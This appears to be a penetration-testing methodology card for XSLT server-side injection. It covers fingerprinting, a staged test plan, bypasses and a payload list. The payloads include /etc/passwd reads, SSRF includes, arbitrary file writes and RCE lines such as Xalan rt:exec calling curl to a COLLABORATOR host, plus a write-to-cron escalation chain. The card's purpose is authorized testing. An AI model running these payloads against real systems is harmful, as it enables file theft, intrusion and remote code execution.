# XSLT Server-Side Injection

`pentesting-web/xslt-server-side-injection-extensible-stylesheet-language-transformations.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xslt-server-side-injection-extensible-stylesheet-language-transformations.md)

> Attacker-controlled XSLT stylesheets processed server-side enable processor fingerprinting, file read/write, SSRF, port scan, and RCE via PHP/Java/.NET extension functions.

## Fire when you see (fingerprints)
- Server-side XML->other-format transformation; stylesheet stored then accessed server-side
- Processor banners from system-property('xsl:vendor'): SAXON/Saxonica, libxslt/GNOME, Xalan/Apache, Microsoft/.NET
- PHP with php:function support (xmlns:php="http://php.net/xsl")
- lxml/Python XSLTAccessControl; XsltSettings.EnableScript / TrustedXslt (.NET)
- PDF generators, report/document converters accepting XML/XSL
- ESI/esi:include with stylesheet attribute


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* a target feature that parses attacker XML/XSL and transforms server-side (PDF/invoice/report export, feed/sitemap transform, doc converter, ESI `esi:include stylesheet=`) is in scope; controlled account; proxy on; OOB/collaborator host ready. *floor:* NO destructive/DoS; file-write & RCE demos benign-only and operator-fired; anything moving real state needs operator approval.
- [P0.2] *trigger:* an input where attacker stylesheet (or XML referencing xsl) is parsed server-side and the result is observable, or blind via OOB. *→* no server-side XSL sink → class N/A, stop.

**P1 · Surface mapping**
- [P1.1] *do:* enumerate transform sinks — uploads accepting .xml/.xsl, params `xml`/`xsl`/`stylesheet`/`template`, export/convert/render + PDF/report generators, ESI stylesheet attr. *expect:* sink list tagged reflected-output vs blind.
- [P1.2] *do:* test stylesheet controllability — full attacker XSL vs XML-only; if XML-only, pull attacker stylesheet via `xsl:import`/`xsl:include` or `<?xml-stylesheet href=...?>` (card Include external XSL). *expect:* confirm attacker XSL reaches the processor (note lxml parses import/include BEFORE the access-control hook — Bypasses).

**P2 · Detection probes**
- [P2.1] *do:* submit fingerprint stylesheet reading system-property xsl:version/vendor/vendor-url/product-* (card Detection; raw detection.xsl — reference, don't repaste). *expect:* vendor banner — SAXON/Saxonica, libxslt/GNOME, Xalan/Apache, Microsoft/.NET — in output or OOB. *→* pass: record vendor → P3 · fail: P2.2.
- [P2.2] *do:* JS canary `<script>confirm("We're good")</script>` in template (card). *expect:* markup lands in output = transform renders even when system-property is suppressed. *→* pass: retry P2.1 for vendor / P3 · fail: P2.3.
- [P2.3] *do:* blind confirm via SSRF `<xsl:include href="http://<collab>/xslt"/>` or `document('http://<collab>:80')` (card). *expect:* collaborator hit from server IP. *→* pass: transform+egress confirmed, vendor via error strings · fail: no XSL processing → N/A.
- [P2.4] *do:* do NOT stop on a failed `document('/etc/passwd')` (libxslt parses it as XML → error). *expect:* XML-parse error ≠ hardening. *→* always proceed to processor-specific primitives per fingerprint (Bypasses/Notes), incl. parser-asymmetry (XXE may fail while XSLT features stay reachable).

**P3 · Confirmation**
- [P3.1] *do:* lock the processor from P2.1 and pick the matching track from the post-fingerprint attack map — libxslt→document/exsl:document/php:function · Saxon→unparsed-text/result-document/Java · Xalan→Java blind · .NET→document+msxsl:script (card Notes). *expect:* one benign read/SSRF primitive lands = confirmed injection.

**P4 · Exploitation ladder** (processor-gated; benign reads first)
- [P4.1] *do:* file read — Saxon `unparsed-text(...)`, PHP `php:function('file_get_contents',...)`, XXE ENTITY SYSTEM file:// (card Payloads). *expect:* file bytes in output/OOB. *floor:* read a benign non-secret file (e.g. /etc/hostname) for PoC; stop at one record on any PII.
- [P4.2] *do:* SSRF / internal reach via document()/xsl:include; probe a couple of known-internal ports only (card Port scan). *expect:* internal response or banner. *floor:* minimal probes, no mass sweep (DoS).
- [P4.3] *do:* PHP dir listing `php:function('opendir')+readdir` or assert var_dump(scandir()) (card). *expect:* webroot listing — scopes the write/exec sink for P5.
- [P4.4] *do:* file write (gated) — XSLT2.0 `xsl:result-document`, Xalan `redirect:write`, libxslt EXSLT `exsl:document method="text"` (card Payloads). *expect:* benign marker at a writable path, re-fetched. *floor:* harmless marker only, operator-fired; XML-encode (`&amp;` not `%26` — Bypasses).
- [P4.5] *do:* RCE primitive — PHP `php:function('shell_exec',...)`, Xalan `rt:exec` (blind), Saxon reflexive `java:java.lang.Runtime` (needs ALLOW_EXTERNAL_FUNCTIONS), .NET `msxsl:script` (needs EnableScript, .NET Framework only) (card Payloads). *expect:* OOB callback or benign `id`/bounded `sleep`. *floor:* operator-approved; non-destructive proof only (DNS/HTTP callback, id, bounded sleep); blind → OOB, never a destructive command.

**P5 · Escalation & chaining**
- [P5.1] *do:* chain confirmed write → execution — write to a web-served path (confirm fetchable), then into an on-host execution sink (cron-polled dir, parser auto-reload path, scheduled-task input) → RCE; exsl:document route on libxslt (card Escalation). *expect:* command executes. *floor:* operator-fired, benign payload.
- [P5.2] *do:* for blind Java/command exec, consolidate proof via DNS/HTTP callback + bounded time-delay (not stdout); pursue the GeoNetwork formatter chain if that stack is present (card Related). *expect:* reliable OOB proof of exec.

**P6 · Validation (8-gate) & evidence**
- [P6.1] 8-gate: reproducible PoC (stylesheet + request) · in-scope sink · demonstrated ceiling (banner / read bytes / OOB hit / benign write / callback) · realistic precondition · controlled-account · honest severity = highest primitive ACTUALLY demonstrated (don't claim RCE from a read). Evidence: submitted stylesheets, raw responses, collaborator logs with source IP, benign-write artifact path+fetch, proxy history; redact any file-read capture, one record then stop on PII.

**P7 · Write-back**
- confirmed / refuted / blocked-by-control (sandboxed processor, EnableScript off, ALLOW_EXTERNAL_FUNCTIONS off, egress filtered) per primitive + evidence ref → card `## Live results` + project memory; record the vendor string + which primitives landed/refuted so the next session skips dead tracks.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** on a replay, a benign primitive lands that is only possible if the attacker stylesheet is executed server-side, appearing ONLY with the injected stylesheet and not the baseline — one of: a vendor banner from `system-property('xsl:vendor')` in the output/OOB; a unique-token OOB callback from the server egress IP via `document()` / `xsl:include` (SSRF or blind Java); a benign non-secret file's bytes returned via `unparsed-text()` / `php:function('file_get_contents',…)`; a harmless marker written to a path then re-fetched; or per-OS read-only command output / an OOB token for RCE.
- **Success shapes:** lock the processor from the `xsl:vendor` banner first, then its track — libxslt/GNOME: `document()`, EXSLT `exsl:document`, PHP `php:function`; Saxon/Saxonica: `unparsed-text()`, `xsl:result-document`, reflexive `java:java.lang.Runtime` (needs `ALLOW_EXTERNAL_FUNCTIONS`); Xalan/Apache: Java `rt:exec` → blind (confirm by OOB / time-delay, not stdout); Microsoft/.NET: `document()` + `msxsl:script` (needs `EnableScript`, .NET Framework only — unsupported on Core/5+). RCE output set: Linux `uid=` / `gid=` · Windows `NT AUTHORITY\…`. A failed `document('/etc/passwd')` on libxslt (parsed as XML) and a blocked Java/.NET call are NOT negatives — fall back to the processor's other primitives (parser asymmetry: input-XML hardened, stylesheet still reachable).
- **Benign proof (floor):** vendor banner / a `<script>confirm()`-style canary / one benign non-secret file (`/etc/hostname`) / a couple of internal ports / a harmless marker re-fetched; RCE proven by an OOB token, `id`, or a bounded `sleep` only; file-write and RCE are operator-fired and non-destructive; XML-encode payloads (`&amp;`, not `%26`); one record then stop on any PII; no mass port sweep (DoS).
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — server-side code execution (OOB callback or per-OS/engine command output observed). Lower rungs scored from the actual primitive: benign file read = High, outbound-only SSRF / port-probe = Medium, vendor-banner / transform-only = Low. Sandbox state (`EnableScript` / `ALLOW_EXTERNAL_FUNCTIONS` off, egress filtered) is recorded as precondition, not folded into the band.
- **Fallback:** clean deterministic oracle (vendor banner / benign file bytes / unique-token OOB callback / per-OS output / benign-write re-fetch).

**Dedup:** per-input · key = each server-side XSL/XML transform sink (host + route-template + the param/upload that reaches the processor) × the processor-gated primitive — each is its own finding/fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Upload fingerprint stylesheet reading system-property('xsl:version'/'xsl:vendor'/'xsl:vendor-url'/'xsl:product-*')
- Confirm SSRF with <xsl:include href="http://127.0.0.1:8000/xslt"/> or document('http://host:port') port scan
- JS injection test: <script>confirm("We're good");</script> in template
- Note document('/etc/passwd') on libxslt often fails (parsed as XML) - NOT proof of hardening; test unparsed-text() and processor-specific primitives instead


## Exploitation
- Read local file: unparsed-text('/etc/passwd','utf-8') (Saxon); document('/etc/passwd'); XXE ENTITY SYSTEM file:///etc/passwd; php:function('file_get_contents',...)
- Directory listing (PHP): php:function('opendir')+readdir; assert var_dump(scandir())
- SSRF / internal port scan via document() / xsl:include / esi:include
- Write file: XSLT2.0 xsl:result-document; Xalan redirect:write; libxslt EXSLT exsl:document to arbitrary writable path
- RCE PHP: php:function('shell_exec','...') / php:function('assert',...)
- RCE Java: Xalan rt:exec via java.lang.Runtime (blind); Saxon reflexive java:java.lang.Runtime (needs SaxonJ-PE/EE ALLOW_EXTERNAL_FUNCTIONS)
- RCE .NET: msxsl:script C# Process.Start (needs EnableScript; .NET Framework only, unsupported .NET Core/5+)
- Call PHP static class methods: php:function('XSL::stringToUrl',...)


## Escalation
- File write to web-served path (confirm) then to execution sink (cron-polled dir, parser auto-reload path, scheduled-task input) -> RCE
- Blind Java/command exec -> pivot to DNS/HTTP callback, file write, time delay (don't rely on stdout)
- exsl:document write into execution sink on libxslt
- GeoNetwork formatter upload chain


## Bypasses
- Parser asymmetry: XML parser hardened (resolve_entities=False/no_network=True) but stylesheet parser still default -> XXE fails but XSLT features reachable
- lxml XSLTAccessControl defaults allow file+network and only mediates transform-time I/O; xsl:import/xsl:include parsed BEFORE the hook so attacker stylesheet still fetched
- Failed document('/etc/passwd') (XML-parse error) does not mean sandboxed - fingerprint then use processor-specific payloads
- Failed Java/.NET exec doesn't rule out doc()/unparsed-text() primitives
- XML encoding not URL encoding when generating shell payloads: use & for literal &, %26 persists literally and breaks redirection


## Payloads
```
system-property('xsl:vendor') fingerprint stylesheet
<xsl:value-of select="unparsed-text('/etc/passwd','utf-8')"/>
<xsl:include href="http://127.0.0.1:8000/xslt"/>
php:function('file_get_contents','/path/to/file') ; php:function('shell_exec','sleep 10')
<exsl:document href="/var/www/html/test.txt" method="text">marker</exsl:document> (extension-element-prefixes="exsl")
Xalan: rt:exec($r,'bash -c curl http://COLLABORATOR/') with xmlns:rt=.../xalan/java/java.lang.Runtime
Saxon: xmlns:rt="java:java.lang.Runtime" rt:exec($r,'bash -c id > /tmp/saxon_pwned')
msxsl:script C# Process.Start("cmd.exe","/c ping attacker")
```


## Tools
- saxonb-xslt (libsaxonb-java)
- PayloadsAllTheThings XSLT Injection
- Fortify vulncat XSLT injection examples (C#/Java/PHP)
- Auto_Wordlists xslt.txt brute-force detection list


## Notes
- XSLT versions 1.0/2.0/3.0; v1 most common; libxslt=GNOME, Xalan=Apache, Saxon=Saxonica
- Post-fingerprint attack map: libxslt->document/exsl:document/php:function; Saxon->unparsed-text/result-document/Java ext; Xalan->Java namespaces blind; .NET->document+msxsl:script
- 0xdf HTB Conversor and IOActive Arnaboldi Blackhat 2015 are primary references


## Related
- network-services-pentesting/pentesting-web/geonetwork.md
- ESI injection (gosecure)

